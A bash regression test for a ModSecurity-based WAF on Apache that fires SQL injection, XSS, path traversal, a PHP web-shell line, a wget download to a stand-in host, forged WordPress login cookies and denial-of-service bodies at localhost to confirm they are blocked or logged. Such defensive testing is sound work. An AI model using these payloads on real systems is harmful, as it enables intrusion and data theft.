#!/usr/bin/env bash
# ServerScrub — on plain Apache (no cPanel) the WAF the installer reports is
# the WAF Apache loads.
#
# testlinux, AlmaLinux 8 with httpd + mod_security and no cPanel, 16 Dec:
# install.sh's ModSecurity hook created /etc/apache2/conf.d (cPanel's layout),
# WAFInstaller took that for EasyApache 4 and wrote its include into a folder
# httpd never reads. install() said the WAF was active, `apachectl -t` passed,
# and a PEAR installer request got 200. An earlier check of the same thing
# "passed" because the distro rule set (mod_security_crs, SecRuleEngine On)
# was the one refusing: that package is removed here, so only ServerScrub's own
# rule can answer 403.
#
# Runs in serverscrub-test:systemd (privileged, systemd as PID 1) with the
# source at /opt/serverscrub-src. Prints "WAFPLAIN pass N fail M"; exit 1 on
# any failure.
set -euo pipefail
pass=0; fail=0
failed=""
check() { if eval "$2"; then pass=$((pass + 1)); echo "ok   $1"; else fail=$((fail + 1)); echo "FAIL $1"; failed+="FAIL $1"$'\n'; fi; }

dnf -y -q install httpd mod_security rsync >/dev/null 2>&1
dnf -y -q remove mod_security_crs >/dev/null 2>&1 || true
check "the distro rule set is not installed, so it cannot be what refuses" "! rpm -q mod_security_crs >/dev/null 2>&1"
install -d /var/www/html; echo ok > /var/www/html/index.html
systemctl start httpd
code() { curl -s -o /dev/null -w '%{http_code}' "$1"; }
check "before ServerScrub, Apache serves the PEAR request (200)" "[[ \$(code 'http://127.0.0.1/?+config-create+/x') == 200 ]]"

rm -rf /root/sg && cp -a /opt/serverscrub-src /root/sg && rm -rf /root/sg/python /root/sg/php /root/sg/database
cd /root/sg
bash install.sh --mode standalone --admin-user owner --admin-pass 'Probe-pass-123' \
     --no-rootkit-tools --no-csf </dev/null >/root/install.log 2>&1 || { tail -20 /root/install.log; }
check "install.sh completes" "[[ -f /usr/local/serverscrub/backend/lib/WAFInstaller.php ]]"
out=$(cd /usr/local/serverscrub && php -r 'define("SG_API", 1); require "backend/config/mode.php";
    foreach (glob("backend/lib/*.php") as $f) { require_once $f; }
    $r = WAFInstaller::install(); echo ($r["success"] ?? false) ? "ok" : ("error: " . ($r["error"] ?? "?"));' 2>&1 | tail -1)
echo "     WAFInstaller::install(): $out"
check "the WAF install reports success" "[[ \$out == ok ]]"
check "its include is where httpd reads it" "[[ -f /etc/httpd/conf.d/zz-serverscrub-waf.conf ]]"
check "and not in cPanel's folder" "[[ ! -f /etc/apache2/conf.d/zz-serverscrub-waf.conf ]]"
check "Apache accepts the configuration" "apachectl -t >/dev/null 2>&1"
check "ServerScrub's own rule refuses the PEAR request: 403" "[[ \$(code 'http://127.0.0.1/?+config-create+/x') == 403 ]]"
check "an ordinary page still answers 200" "[[ \$(code 'http://127.0.0.1/') == 200 ]]"

# Shakaal 4.42.1 #71: SERV-148 cut multipart form text to 32 KB and refused
# more in every mode. A classic-editor save whose field plugin makes the form
# multipart, with a 40 KB page-builder post, got 400 (On) and 413 (Watching).
# Every one of these is an ordinary save and must reach PHP, in both modes.
# A real PHP handler, so "reaches PHP" is measured, not assumed from a 200.
dnf -y -q install php php-fpm >/dev/null 2>&1 || true
systemctl restart php-fpm >/dev/null 2>&1 || true
printf '<?php echo "saved ", strlen($_POST["content"] ?? $_POST["caption"] ?? ""), "\\n";' > /var/www/html/save.php
gen() { head -c "$1" /dev/zero | tr '\0' 'a' > /tmp/mp.txt; }
# Not /dev/urandom: random bytes now and then look like a part boundary and
# EL8's own rule 200003 answers 500 -- a coin flip, not a finding.
php -r 'echo substr(str_repeat("attachment-bytes-0123456789", 185186), 0, 5000000);' > /tmp/mp.bin

# Shakaal 4.42.1 #73: one unauthenticated multipart field held Apache for
# 106 s (455 KB) and for minutes (2 MB). The CRS regexes are quadratic on
# 'aaaa...' and on 'a=a=...'. Measured as httpd CPU, not wall time, so curl
# building a 10 MB body is not counted. Host is a name: a numeric Host makes
# CRS 920350 warn and the whole body goes to the audit log, which is I/O.
httpd_ticks() { local t=0 p; for p in /proc/[0-9]*; do [[ $(cat "$p/comm" 2>/dev/null) == httpd ]] && t=$((t + $(awk '{print $14+$15}' "$p/stat" 2>/dev/null || echo 0))); done; echo $t; }
mkpat() { php -r '$p=$argv[1];$n=(int)$argv[2];echo substr(str_repeat($p,intdiv($n,strlen($p))+1),0,$n);' "$1" "$2" > "$3"; }
# post FILE-FIELD [extra curl args...]: sets CODE and MS (httpd CPU)
post() { local f=$1; shift; local c0; c0=$(httpd_ticks)
  CODE=$(curl -s -m 60 -H 'Host: localhost' -H 'Expect:' -o /dev/null -w '%{http_code}' -F "content=<$f" "$@" http://127.0.0.1/save.php) || true
  MS=$(( ($(httpd_ticks) - c0) * 1000 / $(getconf CLK_TCK) )); }
mkpat 'a' 2097152 /tmp/big2a.txt; mkpat 'a=' 2097152 /tmp/big2.txt; mkpat 'a=' 10444800 /tmp/big10.txt; mkpat 'a' 10444800 /tmp/big10a.txt
# Shakaal 4.42.1 #74: a payload behind 20 KB of padding must still be read,
# in form, upload and JSON bodies (and JSON past 2 MB, read raw). Bodies of
# pathological shape (one 10 MB name, millions of tiny fields) are answered
# within 2 s of CPU too.
head -c 20000 /dev/zero | tr '\0' 'a' > /tmp/pad.txt; head -c 2200000 /dev/zero | tr '\0' 'a' > /tmp/pad2.txt
declare -A PAY=( [pear_own]='+config-create+/tmp/x.php' [rce]=';cat /etc/passwd' [lfi]='../../../../etc/passwd' [php]='<?php system($_GET[1]); ?>' [sqli]="1' UNION SELECT user,password FROM wp_users-- -" [xss]='<script>alert(document.cookie)</script>' )
jstr() { printf '%s' "$1" | php -r 'echo json_encode(stream_get_contents(STDIN));'; }
st() { curl -s -m 60 -H 'Host: localhost' -H 'Expect:' -o /dev/null -w '%{http_code}' "$@" http://127.0.0.1/save.php || true; }
# Shakaal 4.42.1 #75-#80: real Elementor/Gutenberg/WooCommerce/menu request
# shapes (docker/shk-waf-gen.php) and the worst shapes under the flood limits.
php /root/sg/docker/shk-waf-gen.php /tmp/shapes >/dev/null
( cd /tmp/shapes
  P=$(head -c 70000 /dev/zero | tr '\0' a)
  printf 'pad=%s&q=%s' "$P" "1%27%20UNION%20SELECT%20user_login%2Cuser_pass%20FROM%20wp_users--%20-" > byp_sqli
  printf 'pad=%s&f=%s' "$P" "..%2F..%2F..%2F..%2Fetc%2Fpasswd" > byp_lfi
  printf '{"pad":"%s","q":"1%s UNION SELECT user_login,user_pass FROM wp_users-- -"}' "$P" "'" > byp_json
  printf '{"q":"1%s UNION SELECT user_login,user_pass FROM wp_users-- -"}' "'" > json_sqli_s
  P3=$(head -c 3000000 /dev/zero | tr '\0' a); printf '{"pad":"%s","q":"x"}' "$P3" > json_3m; unset P3
  # Elementor save carrying an attack inside "actions": still refused.
  php -r 'parse_str(file_get_contents("el_s"), $q); $q["actions"] = str_replace("Section 0 heading", $argv[1], $q["actions"]); echo http_build_query($q);' -- "1' UNION SELECT user_login,user_pass FROM wp_users-- -" > el_sqli
  php -r 'parse_str(file_get_contents("el_s"), $q); $q["actions"] = str_replace("Section 0 heading", $argv[1], $q["actions"]); echo http_build_query($q);' -- "../../../../etc/passwd" > el_lfi
  php -r 'parse_str(file_get_contents("el_s"), $q); $q["evil"] = "<script>alert(document.cookie)</script>"; echo http_build_query($q);' > el_xss_other
  php -r '$o=[]; for($i=0;$i<9990;$i++){ $o[] = sprintf("%05d", $i).str_repeat("n",1009)."=%3C%3C%3C"; } echo implode("&",$o);' > names10m
  php -r '$o=[]; for($i=0;$i<1000;$i++){ $o[]=sprintf("f%04d=",$i).str_repeat("<",10300); } echo implode("&",$o);' > f1k10m
  php -r '$o=[]; for($i=0;$i<1000;$i++){ $o[]=str_repeat("n",1000).sprintf("%04d=",$i).str_repeat("<",9000); } echo implode("&",$o);' > f1kname
  php -r '$o=[]; for($i=0;$i<24900;$i++){ $o[]=sprintf("f%05d=",$i).str_repeat("%3C",10)."a"; } echo implode("&",$o);' > f25k
  php -r 'echo "x=", str_repeat("<", 10400000);' > big_lt )
CK='Cookie: wordpress_logged_in_abc123=admin%7C1700000000%7Cx'
sp() { # body path ctype [extra curl args] -> code
  local b=$1 u=$2 t=$3; shift 3
  curl -s -m 60 -H 'Host: example.test' -H 'Expect:' -o /dev/null -w '%{http_code}' -H "Content-Type: $t" "$@" --data-binary "@/tmp/shapes/$b" "http://127.0.0.1$u" || echo TIMEOUT
}
UE=application/x-www-form-urlencoded; JS=application/json; AJ=/wp-admin/admin-ajax.php
# shape: one 10 MB name, 10 MB of "&", "a&", "a=&"
for sh in 'a' '&' 'a&' 'a=&' '<a ' ' '; do mkpat "$sh" 10444800 "/tmp/raw_$(printf '%s' "$sh" | od -An -tx1 | tr -d ' \n').txt"; done
{ printf '<script>alert(1)</script>'; cat /tmp/big2.txt; } > /tmp/bigxss.txt
{ printf "1' UNION SELECT user_pass FROM wp_users-- "; cat /tmp/big2.txt; } > /tmp/bigsql.txt
for mode in on detectiononly; do
  (cd /usr/local/serverscrub && php -r 'define("SG_API", 1); require "backend/config/mode.php";
      foreach (glob("backend/lib/*.php") as $f) { require_once $f; } WAFInstaller::setMode($argv[1]);' "$mode") >/dev/null 2>&1 || true
  systemctl restart httpd; sleep 2
  check "[$mode] ServerScrub's WAF config is in the mode asked for" "grep -qi '^ *SecRuleEngine $mode\$' /etc/serverscrub/waf/serverscrub-waf.conf"
  check "[$mode] PHP answers, so a 200 below means the save reached it" \
    "[[ \$(curl -s -F 'content=x' http://127.0.0.1/save.php) == 'saved 1' ]]"
  for kb in 40 120 600; do
    gen $((kb * 1024))
    check "[$mode] classic-editor multipart save with ${kb} KB of post text: 200" \
      "[[ \$(curl -s -o /dev/null -w '%{http_code}' -F 'content=</tmp/mp.txt' -F post_title=t -F action=editpost http://127.0.0.1/save.php) == 200 ]]"
  done
  gen 40960
  check "[$mode] a 5 MB attachment with a 40 KB message: 200" \
    "[[ \$(curl -s -o /dev/null -w '%{http_code}' -F 'caption=</tmp/mp.txt' -F 'file=@/tmp/mp.bin' http://127.0.0.1/save.php) == 200 ]]"
  check "[$mode] the PEAR request is still refused: 403" "[[ \$(code 'http://127.0.0.1/?+config-create+/x') == 403 ]]"
  for f in big2a big2 big10a big10; do
    post /tmp/$f.txt
    check "[$mode] a multipart field of $(( $(stat -c %s /tmp/$f.txt) / 1024 )) KB ($f) is answered 200 within 2 s of httpd CPU (took ${MS} ms)" "[[ $CODE == 200 && $MS -lt 2000 ]]"
  done
  post /tmp/big2.txt --form-string 'x=<script>alert(document.cookie)</script>'; c=$CODE; m=$MS
  post /tmp/bigxss.txt; c2=$CODE; m2=$MS
  post /tmp/bigsql.txt; c3=$CODE; m3=$MS
  mkpat 'a' 1048576 /tmp/pear.txt; post /tmp/pear.txt --form-string 'f=pearcmd'; c4=$CODE
  for k in pear_own rce lfi php sqli xss; do
    v=${PAY[$k]}
    : > /var/log/httpd/error_log
    a=$(st --data-urlencode "pad@/tmp/pad.txt" --data-urlencode "x=$v")
    b=$(st -F "pad=</tmp/pad.txt" --form-string "x=$v")
    c=$(st -H 'Content-Type: application/json' --data-binary "{\"pad\":\"$(cat /tmp/pad.txt)\",\"x\":$(jstr "$v")}")
    printf '{"pad":"%s","x":%s}' "$(cat /tmp/pad2.txt)" "$(jstr "$v")" > /tmp/bj.json; d=$(st -H 'Content-Type: application/json' --data-binary @/tmp/bj.json)
    # 30110-30113 (PEAR) refuse in every mode, by design (4.40.x); the rest follow the mode.
    if [[ $mode == on || $k == pear_own ]]; then want=403; else want=200; fi
    check "[$mode] $k behind 20 KB of padding: form $a, upload $b, JSON $c (want $want)" "[[ $a == $want && $b == $want && $c == $want ]]"
    # #77: JSON past 2 MB cannot be checked, so 30144 refuses it (413) in Blocking.
    if [[ $mode == on ]]; then wantj=413; else wantj=200; fi
    check "[$mode] $k at the end of a 2.2 MB JSON body: $d (want $wantj)" "[[ $d == $wantj ]]"
    # Watching must still SEE it: one ModSecurity entry per request at least.
    # PEAR and SQL injection are not looked for in JSON past 2 MB (read raw):
    # pearcmd takes its arguments from the query string, and libinjection on
    # a whole raw body is not a field check. Known gap, in the findings (#74).
    case $k in pear_own|sqli) min=3;; *) min=4;; esac
    n=$(grep -ac 'ModSecurity: ' /var/log/httpd/error_log || true)
    check "[$mode] each of those $k requests is logged by ModSecurity ($n entries, want $min+)" "[[ $n -ge $min ]]"
  done
  if [[ $mode == on ]]; then refused='[[ $rc == 403 || $rc == 413 ]]'; else refused='[[ $rc != 403 && $rc != 413 && $rc != TIMEOUT ]]'; fi
  # #75: a cookie NAME is not a login. A forged wordpress_logged_in_ cookie
  # on a 70 KB padded attack switched body inspection off (rule 30100).
  for b in byp_sqli:$AJ:$UE byp_lfi:/wp-admin/post.php:$UE byp_json:/wp-json/wp/v2/users:$JS; do
    IFS=: read -r n u t <<<"$b"
    : > /var/log/httpd/error_log; rc=$(sp "$n" "$u" "$t" -H "$CK")
    check "[$mode] $n with a forged login cookie is still inspected: $rc" "$refused && grep -aq 'id \"30' /var/log/httpd/error_log"
  done
  # #77: JSON SQL injection under 16 KB is parsed and refused; JSON past 2 MB
  # cannot be checked, so it is refused in Blocking and logged in Watching.
  : > /var/log/httpd/error_log; rc=$(sp json_sqli_s /api/search $JS)
  check "[$mode] a 62-byte JSON SQL injection is inspected: $rc" "$refused && grep -aq 'ModSecurity: ' /var/log/httpd/error_log"
  : > /var/log/httpd/error_log; rc=$(sp json_3m /api/search $JS)
  check "[$mode] a 3 MB JSON body is refused/logged as uncheckable by 30144: $rc" "$refused && grep -aq 'id \"30144\"' /var/log/httpd/error_log"
  # #78: the refusal for a long field name carries its rule id.
  : > /var/log/httpd/error_log; rc=$(sp adv_longname /contact.php $UE)
  check "[$mode] a 1.1 KB field name is refused/logged WITH its rule id: $rc" "$refused && grep -aq 'id \"30117\"' /var/log/httpd/error_log"
  # #79/#80: genuine saves are not refused, in Blocking either.
  for b in el_s:$AJ:$UE el_m:$AJ:$UE el_l:$AJ:$UE el_xl:$AJ:$UE el_iframe:$AJ:$UE el_iframe_s:$AJ:$UE el_script:$AJ:$UE \
           elpro_form:$AJ:$UE wpforms:$AJ:$UE gb_s:/wp-json/wp/v2/pages/42:$JS gb_m:/wp-json/wp/v2/pages/42:$JS gb_s:/?rest_route=/wp/v2/pages/42:$JS gb_s:/blog/wp-json/wp/v2/posts/7/autosaves:$JS classic_acf:/wp-admin/post.php:$UE \
           woo_checkout:/?wc-ajax=checkout:$UE menu_300:/wp-admin/nav-menus.php:$UE menu_900:/wp-admin/nav-menus.php:$UE jetbackup_restore:/cgi/addons/jetbackup5/api.cgi:$UE; do
    IFS=: read -r n u t <<<"$b"
    rc=$(sp "$n" "$u" "$t")
    check "[$mode] genuine request $n is not refused: $rc" "[[ $rc != 403 && $rc != 413 && $rc != TIMEOUT ]]"
  done
  # ...but an Elementor save is not a pass: an attack inside it, or beside it,
  # still is refused -- and so is PHP in the page field (#81: the PHP-tag
  # check stays on it; a Code Highlight widget with "<?php" is refused).
  for n in el_sqli el_lfi el_xss_other el_codephp el_codephp_s; do
    : > /var/log/httpd/error_log; rc=$(sp "$n" $AJ $UE)
    check "[$mode] Elementor save carrying $n is still refused/logged: $rc" "$refused && grep -aq 'ModSecurity: ' /var/log/httpd/error_log"
  done
  # #81: the editor exemption is for the editor's exact request only. Any
  # other script reached by PATH_INFO, ?rest_route, "//", dot segments, or
  # another method gets every check (Shakaal's docker/shk-waf-exempt.sh).
  pphp='<?php system($_GET[1]); ?>'; pxss='<script>alert(document.cookie)</script>'
  for k in pphp pxss; do v=${!k}; vj=${v//\"/\\\"}
    for u in /save.php/wp-admin/admin-ajax.php /blog/x.php/wp-admin/admin-ajax.php //wp-admin/admin-ajax.php /wp-admin/./admin-ajax.php /wp-admin/admin-ajax.php/x; do
      : > /var/log/httpd/error_log
      rc=$(curl -s -m 30 --path-as-is -H 'Host: example.test' -o /dev/null -w '%{http_code}' --data-urlencode action=elementor_ajax --data-urlencode "actions=$v" "http://127.0.0.1$u" || echo TIMEOUT)
      check "[$mode] $k in actions via $u gets the full checks: $rc" "$refused && grep -aq 'ModSecurity: ' /var/log/httpd/error_log"
    done
    for u in '/save.php?rest_route=/wp/v2/posts/1' /save.php/wp-json/wp/v2/posts/1 /wp-json//wp/v2/posts/1 '/wp-json/wp/v2/posts/1/../../../../save.php' '/wp-json/wp/v2/posts/1?rest_route=/wp/v2/posts/1' /wp-json/wp/v2/users/1 /wp-json/wp/v2/posts; do
      : > /var/log/httpd/error_log
      rc=$(curl -s -m 30 --path-as-is -H 'Host: example.test' -o /dev/null -w '%{http_code}' -H "Content-Type: $JS" --data-binary "{\"content\":\"$vj\"}" "http://127.0.0.1$u" || echo TIMEOUT)
      check "[$mode] $k in JSON content via $u gets the full checks: $rc" "$refused && grep -aq 'ModSecurity: ' /var/log/httpd/error_log"
    done
    : > /var/log/httpd/error_log
    rc=$(curl -s -m 30 -X PUT -H 'Host: example.test' -o /dev/null -w '%{http_code}' -H "Content-Type: $JS" --data-binary "{\"content\":\"$vj\"}" http://127.0.0.1/wp-json/wp/v2/posts/1 || echo TIMEOUT)
    check "[$mode] $k in JSON content by PUT (not the editor's POST) gets the full checks: $rc" "$refused && grep -aq 'ModSecurity: ' /var/log/httpd/error_log"
  done
  # On the exact editor request, PHP in the page field is still refused;
  # only XSS-class HTML is the page's own business (WordPress checks the
  # editor may post unfiltered HTML).
  : > /var/log/httpd/error_log
  rc=$(curl -s -m 30 -H 'Host: example.test' -o /dev/null -w '%{http_code}' -H "Content-Type: $JS" --data-binary '{"content":"<?php system($_GET[1]); ?>"}' http://127.0.0.1/wp-json/wp/v2/posts/1 || echo TIMEOUT)
  check "[$mode] PHP in content of an exact block-editor save is still refused: $rc" "$refused && grep -aq 'id \"30114\"' /var/log/httpd/error_log"
  # #82: Gutenberg as @wordpress/api-fetch really sends it -- ?_locale=user
  # on every call, an update as POST + X-HTTP-Method-Override: PUT, any post
  # type's route, plain permalinks through ?rest_route. Genuine block markup
  # (links, Custom HTML iframes and scripts) passes with no rule firing at
  # all; attacks in the page field, beside it, or on a near-miss request do not.
  gbH=(-H 'Host: example.test' -H "Content-Type: $JS")
  gbo(){ curl -s -m 30 --path-as-is -o /dev/null -w '%{http_code}' "${gbH[@]}" "$@" || echo TIMEOUT; }
  gtxt='<!-- wp:paragraph -->\n<p>Hello <a href=\"/x/\">world</a></p>\n<!-- /wp:paragraph -->'
  gifr='<!-- wp:html -->\n<iframe src=\"https://www.google.com/maps/embed?pb=!1m18\" width=\"600\" height=\"450\" style=\"border:0;\" allowfullscreen=\"\" loading=\"lazy\"></iframe>\n<!-- /wp:html -->'
  gscr='<!-- wp:html -->\n<script async src=\"https://www.googletagmanager.com/gtag/js?id=G-ABC\"></script>\n<!-- /wp:html -->'
  gfaq='<!-- wp:paragraph -->\n<p>Answer \"yes\" or \"no\" on <a href=\"/form/\">the form</a>, delete from your cart, then insert into the form</p>\n<!-- /wp:paragraph -->'
  for k in gtxt gifr gscr gfaq; do gb="{\"id\":42,\"title\":\"My page\",\"content\":\"${!k}\",\"status\":\"publish\"}"
    for u in /wp-json/wp/v2/pages/42 '/wp-json/wp/v2/pages/42?_locale=user' '/wp-json/wp/v2/posts/7/autosaves?_locale=user' '/wp-json/wp/v2/blocks/9?_locale=user' '/wp-json/wp/v2/product/9?_locale=user' '/blog/wp-json/wp/v2/posts/7?_locale=user' '/index.php?rest_route=/wp/v2/pages/42&_locale=user' '/?rest_route=/wp/v2/pages/42&_locale=user'; do
      for ov in '' PUT; do
        : > /var/log/httpd/error_log
        if [[ $ov ]]; then rc=$(gbo -H "X-HTTP-Method-Override: $ov" --data-binary "$gb" "http://127.0.0.1$u"); else rc=$(gbo --data-binary "$gb" "http://127.0.0.1$u"); fi
        check "[$mode] Gutenberg save $k to $u${ov:+ (override $ov)} passes, no rule fires: $rc" "[[ $rc != 403 && $rc != 413 && $rc != TIMEOUT ]] && ! grep -aq 'ModSecurity: ' /var/log/httpd/error_log"
      done
    done
  done
  G='/wp-json/wp/v2/pages/42?_locale=user'
  gba(){ printf '{"id":42,"title":"%s","content":"%s"}' "$1" "$2"; }
  gatt=(
    "PHP tag in content|30114|-H|X-HTTP-Method-Override: PUT|$(gba t '<!-- wp:html --><?php system($_GET[1]); ?><!-- /wp:html -->')|$G"
    "short echo tag in content|30114|-H|X-HTTP-Method-Override: PUT|$(gba t 'x <?= 1 ?>')|$G"
    "shell command in content|30108|-H|X-HTTP-Method-Override: PUT|$(gba t 'a; wget http://e.invalid/x -O /tmp/x')|$G"
    "path traversal in content|30108|-H|X-HTTP-Method-Override: PUT|$(gba t '<img src=\"../../../../etc/passwd\">')|$G"
    "UNION SELECT in content|30151|-H|X-HTTP-Method-Override: PUT|$(gba t "x' union select user_pass from wp_users-- -")|$G"
    "quote OR quote in content|30151|-H|X-HTTP-Method-Override: PUT|$(gba t "1' or '1'='1")|$G"
    "SLEEP() in content|30151|-H|X-HTTP-Method-Override: PUT|$(gba t "1' and sleep(5)-- -")|$G"
    "stacked DROP in content|30151|-H|X-HTTP-Method-Override: PUT|$(gba t "1'; drop table wp_users; -- ")|$G"
    "subselect in content via rest_route|30151|-H|X-HTTP-Method-Override: PUT|$(gba t '1 and (select 1 from wp_users)')|/?rest_route=/wp/v2/pages/42&_locale=user"
    "XSS in the title|30146|-H|X-HTTP-Method-Override: PUT|$(gba '<script>alert(1)</script>' ok)|$G"
    "SQL injection in the title|30150|-H|X-HTTP-Method-Override: PUT|$(gba "1' or '1'='1" ok)|$G"
    "override header on the users route|920450|-H|X-HTTP-Method-Override: PUT|{\"name\":\"x\"}|/wp-json/wp/v2/users/1?_locale=user"
    "override header on another script|920450|-H|X-HTTP-Method-Override: PUT|{\"a\":\"x\"}|/index.php"
    "override DELETE on a page|920450|-H|X-HTTP-Method-Override: DELETE|{\"a\":\"x\"}|$G"
    "override with an extra query argument|920450|-H|X-HTTP-Method-Override: PUT|{\"a\":\"x\"}|/wp-json/wp/v2/pages/42?_locale=user&x=1"
    "Proxy header on a page save|920450|-H|Proxy: http://e.invalid|{\"a\":\"x\"}|$G"
    "X-Method-Override on a page save|920450|-H|X-Method-Override: PUT|{\"a\":\"x\"}|$G"
    "XSS in content, extra query argument|941100|-H|X-Probe: 1|$(gba t '<script>alert(1)</script>')|/wp-json/wp/v2/pages/42?_locale=user&a=1"
    "XSS in content, comments route|941100|-H|X-Probe: 1|$(gba t '<script>alert(1)</script>')|/wp-json/wp/v2/comments/1"
    "XSS in content, rest_route plus another argument|941100|-H|X-Probe: 1|$(gba t '<script>alert(1)</script>')|/index.php?rest_route=/wp/v2/pages/42&_locale=user&b=2"
    "XSS in content, rest_route on another script|941100|-H|X-Probe: 1|$(gba t '<script>alert(1)</script>')|/x.php?rest_route=/wp/v2/pages/42&_locale=user"
  )
  for row in "${gatt[@]}"; do IFS='|' read -r n id h hv body u <<< "$row"
    : > /var/log/httpd/error_log; rc=$(gbo "$h" "$hv" --data-binary "$body" "http://127.0.0.1$u")
    check "[$mode] Gutenberg-shaped $n is refused/logged by $id: $rc" "$refused && grep -aq 'id \"$id\"' /var/log/httpd/error_log"
  done
  # #76: worst shapes under the flood limits answer within 2 s of WAF CPU.
  for n in names10m f1k10m f1kname f25k big_lt adv_9k_long; do
    c0=$(httpd_ticks); rc=$(sp "$n" /contact.php $UE); ms=$(( ($(httpd_ticks) - c0) * 1000 / $(getconf CLK_TCK) ))
    check "[$mode] $n answered ($rc) within 2 s of httpd CPU (took ${ms} ms)" "[[ $rc != TIMEOUT && $ms -lt 2000 ]]"
  done
  for f in /tmp/raw_*.txt; do
    c0=$(httpd_ticks); code=$(curl -s -m 60 -H 'Host: localhost' -H 'Expect:' -o /dev/null -w '%{http_code}' --data-binary @"$f" -H 'Content-Type: application/x-www-form-urlencoded' http://127.0.0.1/save.php || echo TIMEOUT)
    ms=$(( ($(httpd_ticks) - c0) * 1000 / $(getconf CLK_TCK) ))
    # 10 MB of bare "&" is ten million empty fields; ModSecurity's own split
    # of it cost 1.2-3.3 s, 9.6 s under load (#76, #85). 30155 now refuses a
    # form body over 2 MB in phase 1, before the split, so every shape has
    # the same 2 s bound (the 4 s allowance for "&&&" is gone with #85).
    lim=2000
    check "[$mode] 10 MB form body of '$(head -c 3 "$f")...' answered ($code) within $((lim / 1000)) s of httpd CPU (took ${ms} ms)" "[[ $code != TIMEOUT && $ms -lt $lim ]]"
  done
  # #85: a genuine editor save over 2 MB keeps the 10 MB cap on the editor
  # screens; the same body anywhere else is refused in phase 1 (Blocking) or
  # passed unread (Watching). The split cost on the editor screens remains:
  # measured and printed, not bounded here (see the findings, #85).
  php -r '$h=str_repeat("<div class=\"x\"><a href=\"/p/\">Item</a></div>", 60000); echo "action=elementor_ajax&_nonce=abc&editor_post_id=42&actions=" . rawurlencode(json_encode(["save_builder"=>["action"=>"save_builder","data"=>["elements"=>[["settings"=>["html"=>$h]]]]]]));' > /tmp/el3m.txt
  rc=$(curl -s -m 60 -o /dev/null -w '%{http_code}' -H 'Host: example.test' -H "Content-Type: $UE" --data-binary @/tmp/el3m.txt "http://127.0.0.1$AJ" || echo TIMEOUT)
  check "[$mode] a $(( $(stat -c %s /tmp/el3m.txt) / 1048576 )) MB Elementor save to admin-ajax.php is not refused: $rc" "[[ $rc != 403 && $rc != 413 && $rc != TIMEOUT ]]"
  : > /var/log/httpd/error_log
  rc=$(curl -s -m 60 -o /dev/null -w '%{http_code}' -H 'Host: example.test' -H "Content-Type: $UE" --data-binary @/tmp/el3m.txt http://127.0.0.1/contact/ || echo TIMEOUT)
  check "[$mode] the same body to /contact/ is refused (Blocking) or passed unread and logged (Watching) by 30155: $rc" "$refused && grep -aq 'id \"30155\"' /var/log/httpd/error_log"
  head -c 10485000 /dev/zero | tr '\0' '&' > /tmp/amp10.txt
  c0=$(httpd_ticks); rc=$(curl -s -m 60 -H 'Host: example.test' -H 'Expect:' -o /dev/null -w '%{http_code}' --data-binary @/tmp/amp10.txt -H "Content-Type: $UE" "http://127.0.0.1$AJ" || echo TIMEOUT)
  echo "info [$mode] 10 MB of '&' to admin-ajax.php (editor screen, still split): $rc in $(( ($(httpd_ticks) - c0) * 1000 / $(getconf CLK_TCK) )) ms httpd CPU"
  # 4.42.2 (Shakaal 4.42.1 minor b): the same oversized body sent chunked has
  # no Content-Length for 30155; it is read only to 2 MB and refused (30156).
  php -r 'echo str_repeat("a=&", 3495000);' > /tmp/aeq10.txt
  : > /var/log/httpd/error_log
  c0=$(httpd_ticks); rc=$(curl -s -m 60 -H 'Host: example.test' -H 'Expect:' -H 'Transfer-Encoding: chunked' -o /dev/null -w '%{http_code}' --data-binary @/tmp/aeq10.txt -H "Content-Type: $UE" http://127.0.0.1/contact/ || echo TIMEOUT)
  ms=$(( ($(httpd_ticks) - c0) * 1000 / $(getconf CLK_TCK) ))
  check "[$mode] 10 MB of 'a=&' sent chunked to /contact/ is refused/logged by 30156 ($rc) within 2 s of httpd CPU (took ${ms} ms)" "$refused && grep -aq 'id \"30156\"' /var/log/httpd/error_log && [[ $ms -lt 2000 ]]"
  rc=$(curl -s -m 60 -H 'Host: example.test' -H 'Expect:' -H 'Transfer-Encoding: chunked' -o /dev/null -w '%{http_code}' --data-binary @/tmp/el3m.txt -H "Content-Type: $UE" "http://127.0.0.1$AJ" || echo TIMEOUT)
  check "[$mode] the Elementor save sent chunked to admin-ajax.php is not refused: $rc" "[[ $rc != 403 && $rc != 413 && $rc != TIMEOUT ]]"
  rc=$(curl -s -m 60 -H 'Host: example.test' -H 'Transfer-Encoding: chunked' -o /dev/null -w '%{http_code}' --data 'a=1&b=2' -H "Content-Type: $UE" http://127.0.0.1/contact/ || echo TIMEOUT)
  check "[$mode] a small chunked form post passes: $rc" "[[ $rc != 403 && $rc != 413 && $rc != TIMEOUT ]]"
  # Per-site override: an exclusion of 30155 for one site and path (an ACF
  # options page) lets that site's large post through, nobody else's.
  (cd /usr/local/serverscrub && php -r 'define("SG_API", 1); require "backend/config/mode.php";
      foreach (glob("backend/lib/*.php") as $f) { require_once $f; } WAFExclusions::add("30155", "big.test", "/wp-admin/options.php", "ACF options page");
      WAFInstaller::setMode($argv[1]);' "$mode") >/dev/null 2>&1 || true
  systemctl restart httpd; sleep 2
  rc=$(curl -s -m 60 -H 'Host: big.test' -o /dev/null -w '%{http_code}' --data-binary @/tmp/el3m.txt -H "Content-Type: $UE" http://127.0.0.1/wp-admin/options.php || echo TIMEOUT)
  check "[$mode] with 30155 excused for big.test /wp-admin/options.php, its large post passes: $rc" "[[ $rc != 403 && $rc != 413 && $rc != TIMEOUT ]]"
  : > /var/log/httpd/error_log
  rc=$(curl -s -m 60 -H 'Host: other.test' -o /dev/null -w '%{http_code}' --data-binary @/tmp/el3m.txt -H "Content-Type: $UE" http://127.0.0.1/wp-admin/options.php || echo TIMEOUT)
  check "[$mode] and another site's same post is still refused/logged by 30155: $rc" "$refused && grep -aq 'id \"30155\"' /var/log/httpd/error_log"
  rc=$(curl -s -m 60 -H 'Host: big.test' -H 'Transfer-Encoding: chunked' -o /dev/null -w '%{http_code}' --data-binary @/tmp/el3m.txt -H "Content-Type: $UE" http://127.0.0.1/wp-admin/options.php || echo TIMEOUT)
  check "[$mode] the exclusion covers the chunked form too (30156, 30157): $rc" "[[ $rc != 403 && $rc != 413 && $rc != TIMEOUT ]]"
  (cd /usr/local/serverscrub && php -r 'define("SG_API", 1); require "backend/config/mode.php";
      foreach (glob("backend/lib/*.php") as $f) { require_once $f; } foreach (WAFExclusions::all() as $r) { WAFExclusions::remove((int) $r["id"]); }
      WAFInstaller::setMode($argv[1]);' "$mode") >/dev/null 2>&1 || true
  systemctl restart httpd; sleep 2
  if [[ $mode == on ]]; then
